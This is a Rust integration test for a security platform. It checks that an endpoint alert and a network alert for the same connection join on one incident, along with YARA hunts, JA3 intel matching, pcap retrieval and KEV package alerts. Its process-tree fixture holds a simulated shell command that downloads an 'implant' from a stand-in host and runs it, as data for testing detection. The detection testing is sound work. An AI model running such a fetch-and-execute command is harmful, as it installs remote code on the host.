//! Stage 2 glued together, in process: an endpoint agent reports a process
//! tree, a second agent's sensor module (the real `NdrSensor`, fed a pcap
//! fixture) reports the same connection from the wire. One incident holds the
//! endpoint alert and the network alert, joined on the flow's Community ID and
//! the storyline behind it; a JA3 fingerprint indicator tags the TLS session;
//! the flow's packets come back through the agent command channel; a YARA hunt
//! reaches agent policy under its hunt id; and a KEV-listed package in an
//! inventory raises an alert and shows on the endpoint's vulnerability list.

use axum::Router;
use axum::body::Body;
use axum::http::{Method, Request, StatusCode, header};
use http_body_util::BodyExt;
use secops_agent::sensor::{Sensor, SensorContext};
use secops_core::Event;
use secops_core::agent::{Action, Command, Policy};
use secops_server::auth::{self, Role};
use secops_server::{App, Background, Config};
use serde_json::{Value, json};
use std::net::IpAddr;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::{Duration, Instant};
use time::OffsetDateTime;
use tower::ServiceExt;

const PASSWORD: &str = "a long test password";

fn repo() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../..")
}

struct Server {
    app: Arc<App>,
    bg: Option<Background>,
    router: Router,
    cookie: String,
    csrf: String,
    _dir: tempfile::TempDir,
}

struct Reply {
    status: StatusCode,
    body: Value,
    bytes: Vec<u8>,
}

impl Server {
    async fn start() -> Server {
        let dir = tempfile::tempdir().unwrap();
        let cfg: Config = toml::from_str(&format!(
            r#"
            data_dir = {data:?}
            ui_dir = {ui:?}
            [web]
            bind = "127.0.0.1:0"
            [ingest]
            syslog_udp = "127.0.0.1:0"
            [detect]
            rules_dir = {rules:?}
            playbooks_dir = {playbooks:?}
            [intel]
            inbox = {inbox:?}
            "#,
            data = dir.path().join("data"),
            ui = repo().join("ui"),
            rules = repo().join("rules"),
            playbooks = repo().join("playbooks"),
            inbox = dir.path().join("inbox"),
        ))
        .unwrap();
        let cfg = Config {
            ingest: secops_server::config::Ingest {
                syslog_tcp: None,
                gelf_udp: None,
                gelf_tcp: None,
                ..cfg.ingest
            },
            ..cfg
        };
        let (app, bg) = App::start(cfg).await.unwrap();
        auth::create_user(&app.db(), "admin", PASSWORD, Role::Admin).unwrap();
        let mut s = Server {
            router: secops_server::router(app.clone()),
            app,
            bg: Some(bg),
            cookie: String::new(),
            csrf: String::new(),
            _dir: dir,
        };
        let r = s
            .send(
                Request::post("/api/login")
                    .header(header::CONTENT_TYPE, "application/json")
                    .body(Body::from(
                        json!({"username": "admin", "password": PASSWORD}).to_string(),
                    ))
                    .unwrap(),
            )
            .await;
        assert_eq!(r.status, StatusCode::OK);
        s.csrf = r.body["csrf"].as_str().unwrap().to_owned();
        s
    }

    async fn send(&mut self, req: Request<Body>) -> Reply {
        let resp = self.router.clone().oneshot(req).await.unwrap();
        let status = resp.status();
        if let Some(c) = resp.headers().get(header::SET_COOKIE) {
            self.cookie = c.to_str().unwrap().split(';').next().unwrap().to_owned();
        }
        let bytes = resp
            .into_body()
            .collect()
            .await
            .unwrap()
            .to_bytes()
            .to_vec();
        let body = serde_json::from_slice(&bytes).unwrap_or(Value::Null);
        Reply {
            status,
            body,
            bytes,
        }
    }

    async fn call(&mut self, method: Method, path: &str, body: Option<Value>) -> Reply {
        let mut b = Request::builder()
            .method(method.clone())
            .uri(path)
            .header(header::COOKIE, &self.cookie);
        if method != Method::GET {
            b = b.header("x-csrf-token", &self.csrf);
        }
        let req = match body {
            Some(v) => b
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(v.to_string())),
            None => b.body(Body::empty()),
        };
        self.send(req.unwrap()).await
    }

    async fn agent(&mut self, method: Method, path: &str, auth: &str, body: Vec<u8>) -> Reply {
        let req = Request::builder()
            .method(method)
            .uri(path)
            .header(header::AUTHORIZATION, auth)
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(body))
            .unwrap();
        self.send(req).await
    }

    /// Enrolls a host and returns its agent id and `Authorization` value.
    async fn enroll(&mut self, token: &str, host: &str, os: &str) -> (String, String) {
        let body = json!({"token": token, "hostname": host, "machine_id": format!("m-{host}"),
            "os": os, "kernel": "6.12.1", "version": "0.1.0"});
        let r = self
            .send(
                Request::post("/api/agent/enroll")
                    .header(header::CONTENT_TYPE, "application/json")
                    .body(Body::from(body.to_string()))
                    .unwrap(),
            )
            .await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.body);
        let id = r.body["agent_id"].as_str().unwrap().to_owned();
        let auth = format!("Agent {id}:{}", r.body["secret"].as_str().unwrap());
        (id, auth)
    }

    async fn post_events(&mut self, auth: &str, events: &[Event]) {
        let r = self
            .agent(
                Method::POST,
                "/api/agent/events",
                auth,
                serde_json::to_vec(events).unwrap(),
            )
            .await;
        assert_eq!(r.body["accepted"], events.len(), "{}", r.body);
    }

    /// The commands a heartbeat hands the agent.
    async fn heartbeat(&mut self, auth: &str) -> Vec<Command> {
        let r = self
            .agent(
                Method::POST,
                "/api/agent/heartbeat",
                auth,
                br#"{"version":"0.1.0"}"#.to_vec(),
            )
            .await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.body);
        serde_json::from_value(r.body["commands"].clone()).unwrap()
    }

    /// The first row of a search, once the store has committed one.
    async fn search(&mut self, query: &str) -> Value {
        let deadline = Instant::now() + Duration::from_secs(20);
        loop {
            let r = self
                .call(
                    Method::POST,
                    "/api/search",
                    Some(json!({"query": query, "from": "-1h", "limit": 10})),
                )
                .await;
            assert_eq!(r.status, StatusCode::OK, "{query}: {}", r.body);
            if let Some(row) = r.body["rows"].as_array().and_then(|a| a.first()) {
                return row.clone();
            }
            assert!(Instant::now() < deadline, "timed out searching {query}");
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
    }

    /// Repeats a check until it holds: the writer commits about once a second.
    async fn until(&mut self, what: &str, path: &str, ok: impl Fn(&Value) -> bool) -> Value {
        let deadline = Instant::now() + Duration::from_secs(20);
        loop {
            let r = self.call(Method::GET, path, None).await;
            if r.status == StatusCode::OK && ok(&r.body) {
                return r.body;
            }
            assert!(
                Instant::now() < deadline,
                "timed out waiting for {what}: {}",
                r.body
            );
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
    }
}

// --- the pcap fixture -----------------------------------------------------------

fn tcp_frame(
    src: ([u8; 4], u16),
    dst: ([u8; 4], u16),
    seq: u32,
    ack: u32,
    flags: u8,
    data: &[u8],
) -> Vec<u8> {
    let mut t = Vec::new();
    t.extend_from_slice(&src.1.to_be_bytes());
    t.extend_from_slice(&dst.1.to_be_bytes());
    t.extend_from_slice(&seq.to_be_bytes());
    t.extend_from_slice(&ack.to_be_bytes());
    t.extend_from_slice(&[0x50, flags, 0xff, 0xff, 0, 0, 0, 0]);
    t.extend_from_slice(data);
    let mut ip = vec![0x45, 0];
    ip.extend_from_slice(&((20 + t.len()) as u16).to_be_bytes());
    ip.extend_from_slice(&[0, 1, 0x40, 0, 64, 6, 0, 0]);
    ip.extend_from_slice(&src.0);
    ip.extend_from_slice(&dst.0);
    ip.extend(t);
    let mut f = vec![2, 0, 0, 0, 0, 0x0b, 2, 0, 0, 0, 0, 0x0a, 0x08, 0x00];
    f.extend(ip);
    f
}

fn ext(t: u16, data: &[u8]) -> Vec<u8> {
    let mut v = t.to_be_bytes().to_vec();
    v.extend_from_slice(&(data.len() as u16).to_be_bytes());
    v.extend_from_slice(data);
    v
}

/// A TLS 1.2 ClientHello record with a server name.
fn client_hello(sni: &str) -> Vec<u8> {
    let mut body = vec![3, 3];
    body.extend_from_slice(&[7; 32]);
    body.push(0);
    let ciphers: [u16; 4] = [0xc02b, 0xc02f, 0x009c, 0x002f];
    body.extend_from_slice(&((ciphers.len() * 2) as u16).to_be_bytes());
    for c in ciphers {
        body.extend_from_slice(&c.to_be_bytes());
    }
    body.extend_from_slice(&[1, 0]);
    let mut exts = Vec::new();
    let mut name = ((sni.len() + 3) as u16).to_be_bytes().to_vec();
    name.push(0);
    name.extend_from_slice(&(sni.len() as u16).to_be_bytes());
    name.extend_from_slice(sni.as_bytes());
    exts.extend(ext(0, &name));
    exts.extend(ext(0x000a, &[0, 4, 0, 0x1d, 0, 0x17]));
    exts.extend(ext(0x000b, &[1, 0]));
    exts.extend(ext(0x000d, &[0, 4, 4, 3, 8, 4]));
    body.extend_from_slice(&(exts.len() as u16).to_be_bytes());
    body.extend_from_slice(&exts);
    let mut hs = vec![1, 0, (body.len() >> 8) as u8, body.len() as u8];
    hs.extend_from_slice(&body);
    let mut r = vec![22, 3, 1];
    r.extend_from_slice(&(hs.len() as u16).to_be_bytes());
    r.extend_from_slice(&hs);
    r
}

const CLIENT: ([u8; 4], u16) = ([10, 0, 0, 5], 50_000);
const SERVER: ([u8; 4], u16) = ([203, 0, 113, 7], 443);

/// One TLS connection from the web server to the outside, start to end, as a
/// classic pcap stamped from `t0`; returns the file and its frame count.
fn tls_capture(t0: OffsetDateTime) -> (Vec<u8>, usize) {
    use secops_ndr::decode::{LINKTYPE_ETHERNET, TCP_ACK, TCP_FIN, TCP_SYN};
    let hello = client_hello("updates.example.org");
    let (c, s) = (CLIENT, SERVER);
    let (cs, ss) = (1000u32, 5000u32);
    let frames = [
        tcp_frame(c, s, cs, 0, TCP_SYN, b""),
        tcp_frame(s, c, ss, cs + 1, TCP_SYN | TCP_ACK, b""),
        tcp_frame(c, s, cs + 1, ss + 1, TCP_ACK, b""),
        tcp_frame(c, s, cs + 1, ss + 1, TCP_ACK, &hello),
        tcp_frame(s, c, ss + 1, cs + 1 + hello.len() as u32, TCP_ACK, b""),
        tcp_frame(
            c,
            s,
            cs + 1 + hello.len() as u32,
            ss + 1,
            TCP_FIN | TCP_ACK,
            b"",
        ),
        tcp_frame(
            s,
            c,
            ss + 1,
            cs + 2 + hello.len() as u32,
            TCP_FIN | TCP_ACK,
            b"",
        ),
        tcp_frame(c, s, cs + 2 + hello.len() as u32, ss + 2, TCP_ACK, b""),
    ];
    let start = t0.unix_timestamp_nanos() as i64;
    let mut w = secops_ndr::pcap::PcapWriter::new(Vec::new(), LINKTYPE_ETHERNET, 65535).unwrap();
    for (i, f) in frames.iter().enumerate() {
        w.write(start + i as i64 * 10_000_000, f, f.len()).unwrap();
    }
    (w.into_inner(), frames.len())
}

// --- the process tree fixture -----------------------------------------------------

fn proc_event(
    t: OffsetDateTime,
    entity: &str,
    parent: &str,
    pid: u32,
    exe: &str,
    cmd: &str,
) -> Event {
    let name = exe.rsplit('/').next().unwrap();
    let mut e = Event::new("agent", "", &format!("{name} started"));
    e.time = t;
    e.kind = "edr.process".into();
    e.action = Some("process_start".into());
    e.process = Some(name.into());
    e.user = Some("www-data".into());
    for (k, v) in [
        ("process.entity_id", entity),
        ("process.parent.entity_id", parent),
        ("process.executable", exe),
        ("process.command_line", cmd),
    ] {
        e.fields.insert(k.into(), v.into());
    }
    e.fields.insert("process.pid".into(), pid.to_string());
    e
}

fn ip(a: [u8; 4]) -> IpAddr {
    IpAddr::from(a)
}

/// nginx starts a shell that downloads and runs an implant from /tmp, which
/// opens the TLS connection the sensor sees. No user, address or host is
/// shared with the sensor's view, so only the XDR keys can join the alerts.
fn process_tree(t: OffsetDateTime) -> (Vec<Event>, String) {
    let cid = secops_core::community_id(6, ip(CLIENT.0), CLIENT.1, ip(SERVER.0), SERVER.1);
    let mut nginx = proc_event(
        t,
        "e-nginx",
        "e-init",
        300,
        "/usr/sbin/nginx",
        "nginx: worker process",
    );
    nginx.user = Some("http".into());
    let mut sh = proc_event(
        t,
        "e-sh",
        "e-nginx",
        301,
        "/usr/bin/sh",
        "sh -c curl -so /tmp/.x/implant https://dl.example.net/i && /tmp/.x/implant",
    );
    sh.fields
        .insert("process.parent.name".into(), "nginx".into());
    let implant = proc_event(
        t,
        "e-implant",
        "e-sh",
        302,
        "/tmp/.x/implant",
        "/tmp/.x/implant",
    );
    let mut net = Event::new("agent", "", "implant tcp 10.0.0.5:50000 -> 203.0.113.7:443");
    net.time = t;
    net.kind = "edr.network".into();
    net.action = Some("connection_open".into());
    net.process = Some("implant".into());
    for (k, v) in [
        ("process.entity_id", "e-implant"),
        ("process.executable", "/tmp/.x/implant"),
        ("process.pid", "302"),
        ("network.transport", "tcp"),
        ("network.direction", "outbound"),
        ("source.port", "50000"),
        ("destination.port", "443"),
    ] {
        net.fields.insert(k.into(), v.into());
    }
    net.fields
        .insert("network.community_id".into(), cid.clone());
    net.src_ip = Some("10.0.0.5".into());
    net.dst_ip = Some("203.0.113.7".into());
    (vec![nginx, sh, implant, net], cid)
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn endpoint_network_and_intel_meet_on_one_incident() {
    let mut s = Server::start().await;
    let now = OffsetDateTime::now_utc();

    // Vulnerability intelligence as the feeds would bring it (test copies of CISA KEV and the
    // Arch tracker), and a YARA hunt for the agents.
    let data = repo().join("crates/secops-intel/tests/data");
    let read = |f: &str| std::fs::read_to_string(data.join(f)).unwrap();
    s.app.intel.import_kev(&read("kev.json"), now).unwrap();
    s.app
        .intel
        .import_arch_tracker(&read("arch-all.json"), now)
        .unwrap();
    let hunt = s
        .call(
            Method::POST,
            "/api/intel/hunts",
            Some(
                json!({"name": "implant strings", "kind": "yara", "severity": "high",
                "source": "rule ImplantBeacon { strings: $a = \"beacon-v2\" condition: $a }"}),
            ),
        )
        .await;
    assert_eq!(hunt.status, StatusCode::CREATED, "{}", hunt.body);
    let hunt_id = hunt.body["id"].as_i64().unwrap();

    // Two hosts enroll: the web server and the sensor VM on the mirror port.
    let t = s
        .call(
            Method::POST,
            "/api/fleet/tokens",
            Some(json!({"label": "stage3", "hours": 1, "max_uses": 2})),
        )
        .await;
    let token = t.body["token"].as_str().unwrap().to_owned();
    let (web, web_auth) = s.enroll(&token, "web1", "Arch Linux").await;
    let (sensor_id, sensor_auth) = s
        .enroll(&token, "sensor1", "Debian GNU/Linux 12 (bookworm)")
        .await;

    // The hunt is in agent policy under its hunt id, so yara_scan names hunts.
    let p = s
        .agent(Method::GET, "/api/agent/policy", &web_auth, Vec::new())
        .await;
    let policy: Policy = serde_json::from_value(p.body.clone()).unwrap();
    assert_eq!(policy.yara.rules.len(), 1, "{}", p.body);
    assert_eq!(policy.yara.rules[0].id, hunt_id.to_string());
    assert_eq!(policy.yara.rules[0].name, "implant strings");
    let r = s
        .call(
            Method::POST,
            &format!("/api/fleet/agents/{web}/actions/yara_scan"),
            Some(json!({"paths": ["/tmp"], "rule_ids": [hunt_id.to_string()]})),
        )
        .await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.body);

    // The sensor agent's module reads the capture, exactly as on a mirror port.
    let dir = tempfile::tempdir().unwrap();
    let t0 = now - time::Duration::seconds(120);
    let (pcap, frames) = tls_capture(t0);
    let file = dir.path().join("mirror.pcap");
    std::fs::write(&file, pcap).unwrap();
    let (tx, mut rx) = tokio::sync::mpsc::channel::<Event>(1000);
    let ctx = SensorContext {
        config: secops_agent::config::SensorConfig {
            enabled: true,
            settings: toml::from_str(&format!(
                "pcap_file = {:?}\nhostname = \"sensor1\"",
                file.display().to_string()
            ))
            .unwrap(),
        },
        policy: policy.sensor.clone(),
        edge_filter: Default::default(),
        sink: secops_agent::events::EventSink::new(
            tx,
            Arc::new(secops_agent::events::Stats::default()),
        ),
        state_dir: dir.path().join("sensor-state"),
    };
    let sensor = secops_agent::ndr_sensor::NdrSensor::new();
    sensor.start(&ctx).unwrap();
    let totals = sensor.stop_and_wait(false).unwrap();
    assert_eq!(totals.packets, frames as u64);
    let mut wire = Vec::new();
    while let Ok(e) = rx.try_recv() {
        wire.push(e);
    }
    let tls = wire
        .iter()
        .find(|e| e.kind == "ndr.tls")
        .expect("the sensor parsed the ClientHello");
    let ja3 = tls.fields["tls.client.ja3"].clone();
    assert_eq!(ja3.len(), 32);

    // A feed lists that JA3 as a known implant's TLS stack.
    let r = s
        .call(
            Method::POST,
            "/api/intel",
            Some(
                json!({"type": "fingerprint", "value": ja3, "source": "ja3-feed",
                "confidence": 90, "severity": "high", "tags": ["implant"],
                "description": "TLS stack of a known implant"}),
            ),
        )
        .await;
    assert!(r.status.is_success(), "{}", r.body);

    // The endpoint reports its process tree, then the sensor reports the wire.
    let (tree, cid) = process_tree(t0);
    assert_eq!(
        tls.fields["network.community_id"], cid,
        "the agent and the sensor compute one Community ID"
    );
    s.post_events(&web_auth, &tree).await;
    let edr = s
        .until(
            "the endpoint alert",
            "/api/alerts?rule=edr-exec-from-tmp",
            |b| b.as_array().is_some_and(|a| !a.is_empty()),
        )
        .await;
    let edr = edr[0].clone();
    s.post_events(&sensor_auth, &wire).await;
    let ndr = s
        .until(
            "the network alert",
            "/api/alerts?rule=ndr-tls-intel-match",
            |b| b.as_array().is_some_and(|a| !a.is_empty()),
        )
        .await;
    let ndr = ndr[0].clone();

    // The JA3 indicator matched the session on ingest.
    let hit = s.search("kind=ndr.tls tags=\"ioc:ja3-feed\"").await;
    assert_eq!(hit["threat.indicator.value"], ja3.as_str(), "{hit}");
    assert_eq!(hit["threat.indicator.type"], "fingerprint");
    assert_eq!(hit["agent.id"], sensor_id.as_str());

    // One incident holds both, though they share no host, user or address.
    let ents = |a: &Value| -> Vec<String> {
        a["entities"]
            .as_array()
            .unwrap()
            .iter()
            .map(|e| {
                format!(
                    "{}:{}",
                    e["kind"].as_str().unwrap(),
                    e["value"].as_str().unwrap()
                )
            })
            .collect()
    };
    let (e1, e2) = (ents(&edr), ents(&ndr));
    assert!(e1.iter().all(|e| !e2.contains(e)), "{e1:?} {e2:?}");
    assert_eq!(edr["incident_id"], ndr["incident_id"], "{edr} {ndr}");
    let inc = edr["incident_id"].as_str().unwrap().to_owned();
    let x = s
        .call(Method::GET, &format!("/api/incidents/{inc}/xdr"), None)
        .await;
    assert_eq!(x.status, StatusCode::OK, "{}", x.body);
    assert!(
        x.body["keys"]
            .as_array()
            .unwrap()
            .contains(&json!({"kind": "community_id", "value": cid})),
        "{}",
        x.body
    );
    assert!(
        x.body["keys"]
            .as_array()
            .unwrap()
            .contains(&json!({"kind": "storyline", "value": "e-nginx"})),
        "{}",
        x.body
    );
    let flow = &x.body["flows"][0];
    assert_eq!(flow["community_id"], cid.as_str());
    assert_eq!(flow["dst_port"], "443");
    assert_eq!(flow["sensor"], "sensor1");
    let story = s
        .call(
            Method::GET,
            &format!("/api/edr/storyline?incident={inc}"),
            None,
        )
        .await;
    let ids: Vec<&str> = story.body["graph"]["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n["id"].as_str().unwrap())
        .collect();
    assert!(
        ids.contains(&"e-implant") && ids.contains(&format!("net:{cid}").as_str()),
        "{ids:?}"
    );

    // The flow page offers the packets; asking queues a pcap command for the sensor agent.
    let enc = cid
        .replace('+', "%2B")
        .replace('/', "%2F")
        .replace('=', "%3D");
    let f = s
        .call(Method::GET, &format!("/api/network/flow?id={enc}"), None)
        .await;
    assert_eq!(f.body["pcap"]["available"], true, "{}", f.body["pcap"]);
    assert_eq!(f.body["pcap"]["agent_id"], sensor_id.as_str());
    let q = s
        .call(Method::GET, &format!("/api/network/pcap?id={enc}"), None)
        .await;
    assert_eq!(q.status, StatusCode::ACCEPTED, "{}", q.body);
    let cmd_id = q.body["command_id"].as_str().unwrap().to_owned();
    let again = s
        .call(Method::GET, &format!("/api/network/pcap?id={enc}"), None)
        .await;
    assert_eq!(
        again.body["command_id"],
        cmd_id.as_str(),
        "a second click reuses the command"
    );
    let poll = format!("/api/network/pcap?command={cmd_id}");
    assert_eq!(
        s.call(Method::GET, &poll, None).await.status,
        StatusCode::ACCEPTED
    );

    // The sensor agent takes it with its heartbeat and runs it as the agent does.
    let cmds = s.heartbeat(&sensor_auth).await;
    let cmd = cmds
        .iter()
        .find(|c| c.id == cmd_id)
        .expect("the pcap command");
    assert!(matches!(&cmd.action, Action::Pcap { community_id, .. } if *community_id == cid));
    let policy = Policy::default();
    let mut table = secops_agent::proc::ProcessTable::new(
        secops_agent::proc::ProcFs::system(),
        &sensor_id,
        1 << 20,
    );
    let mut no_sockets = || Ok(Vec::new());
    let mut actx = secops_agent::respond::Ctx {
        policy: &policy,
        table: &mut table,
        state_dir: dir.path().join("sensor-state"),
        runner: &secops_agent::respond::SystemRunner,
        server: (vec![], 443),
        sockets: &mut no_sockets,
        sensor: Some(&sensor as &dyn Sensor),
        now: OffsetDateTime::now_utc(),
    };
    let outcome = secops_agent::respond::execute(&mut actx, &cmd.action);
    assert!(outcome.ok, "{}", outcome.output);
    let up = s
        .agent(
            Method::PUT,
            &format!("/api/agent/files/{cmd_id}"),
            &sensor_auth,
            outcome.file.unwrap(),
        )
        .await;
    assert_eq!(up.status, StatusCode::OK, "{}", up.body);
    let r = s
        .agent(
            Method::POST,
            &format!("/api/agent/commands/{cmd_id}/result"),
            &sensor_auth,
            json!({"status": "done", "output": outcome.output})
                .to_string()
                .into_bytes(),
        )
        .await;
    assert_eq!(r.body["state"], "done", "{}", r.body);
    let got = s.call(Method::GET, &poll, None).await;
    assert_eq!(got.status, StatusCode::OK);
    let mut reader = secops_ndr::pcap::PcapReader::new(&got.bytes[..]).unwrap();
    let mut buf = Vec::new();
    let mut n = 0;
    while reader.next_packet(&mut buf).unwrap().is_some() {
        n += 1;
    }
    assert_eq!(n, frames, "every packet of the flow round-trips");

    // An inventory with a KEV-listed package raises an alert and lists the hit.
    let r = s
        .call(
            Method::POST,
            &format!("/api/fleet/agents/{web}/actions/inventory"),
            Some(json!({})),
        )
        .await;
    let inv = r.body["id"].as_str().unwrap().to_owned();
    s.heartbeat(&web_auth).await;
    let out = json!({"manager": "pacman", "count": 3, "packages": [
        {"name": "xz", "version": "5.6.1-2"},
        {"name": "openssl", "version": "3.3.1-1"},
        {"name": "vim", "version": "9.1.0000-1"},
    ]});
    let r = s
        .agent(
            Method::POST,
            &format!("/api/agent/commands/{inv}/result"),
            &web_auth,
            json!({"status": "done", "output": out})
                .to_string()
                .into_bytes(),
        )
        .await;
    assert_eq!(r.body["state"], "done", "{}", r.body);
    let kev = s
        .until(
            "the KEV alert",
            "/api/alerts?rule=edr-kev-vulnerable-package",
            |b| b.as_array().is_some_and(|a| !a.is_empty()),
        )
        .await;
    assert_eq!(kev.as_array().unwrap().len(), 1);
    assert!(
        kev[0]["entities"]
            .as_array()
            .unwrap()
            .contains(&json!({"kind": "host", "value": "web1"})),
        "{}",
        kev[0]
    );
    let ev = s
        .until(
            "the KEV alert's event",
            &format!("/api/alerts/{}", kev[0]["id"].as_str().unwrap()),
            |b| b["events"].as_array().is_some_and(|a| !a.is_empty()),
        )
        .await;
    let ev = &ev["events"][0];
    assert_eq!(ev["kind"], "edr.vulnerability");
    assert_eq!(ev["fields"]["package.name"], "xz", "{ev}");
    assert_eq!(ev["fields"]["vulnerability.cve"], "CVE-2024-3094");
    assert_eq!(ev["fields"]["agent.id"], web.as_str());
    let v = s
        .call(Method::GET, &format!("/api/fleet/agents/{web}/vulns"), None)
        .await;
    assert_eq!(v.body["os_family"], "arch");
    assert_eq!(v.body["kev"], 1, "{}", v.body);
    assert_eq!(v.body["hits"][0]["package"], "xz");
    assert_eq!(v.body["hits"][0]["kev"], true);
    assert!(v.body["hits"].as_array().unwrap().len() >= 2, "{}", v.body);

    // The same inventory again raises nothing new.
    let r = s
        .call(
            Method::POST,
            &format!("/api/fleet/agents/{web}/actions/inventory"),
            Some(json!({})),
        )
        .await;
    let inv2 = r.body["id"].as_str().unwrap().to_owned();
    s.heartbeat(&web_auth).await;
    s.agent(
        Method::POST,
        &format!("/api/agent/commands/{inv2}/result"),
        &web_auth,
        json!({"status": "done", "output": out})
            .to_string()
            .into_bytes(),
    )
    .await;
    tokio::time::sleep(Duration::from_millis(1500)).await;
    let kev = s
        .call(
            Method::GET,
            "/api/alerts?rule=edr-kev-vulnerable-package",
            None,
        )
        .await;
    assert_eq!(kev.body.as_array().unwrap().len(), 1);

    // A viewer sees the flow but may not pull packets.
    auth::create_user(&s.app.db(), "viewer", PASSWORD, Role::Viewer).unwrap();
    let r = s
        .send(
            Request::post("/api/login")
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(
                    json!({"username": "viewer", "password": PASSWORD}).to_string(),
                ))
                .unwrap(),
        )
        .await;
    s.csrf = r.body["csrf"].as_str().unwrap().to_owned();
    assert_eq!(
        s.call(Method::GET, &poll, None).await.status,
        StatusCode::FORBIDDEN
    );

    let bg = s.bg.take().unwrap();
    bg.shutdown(&s.app).await;
}
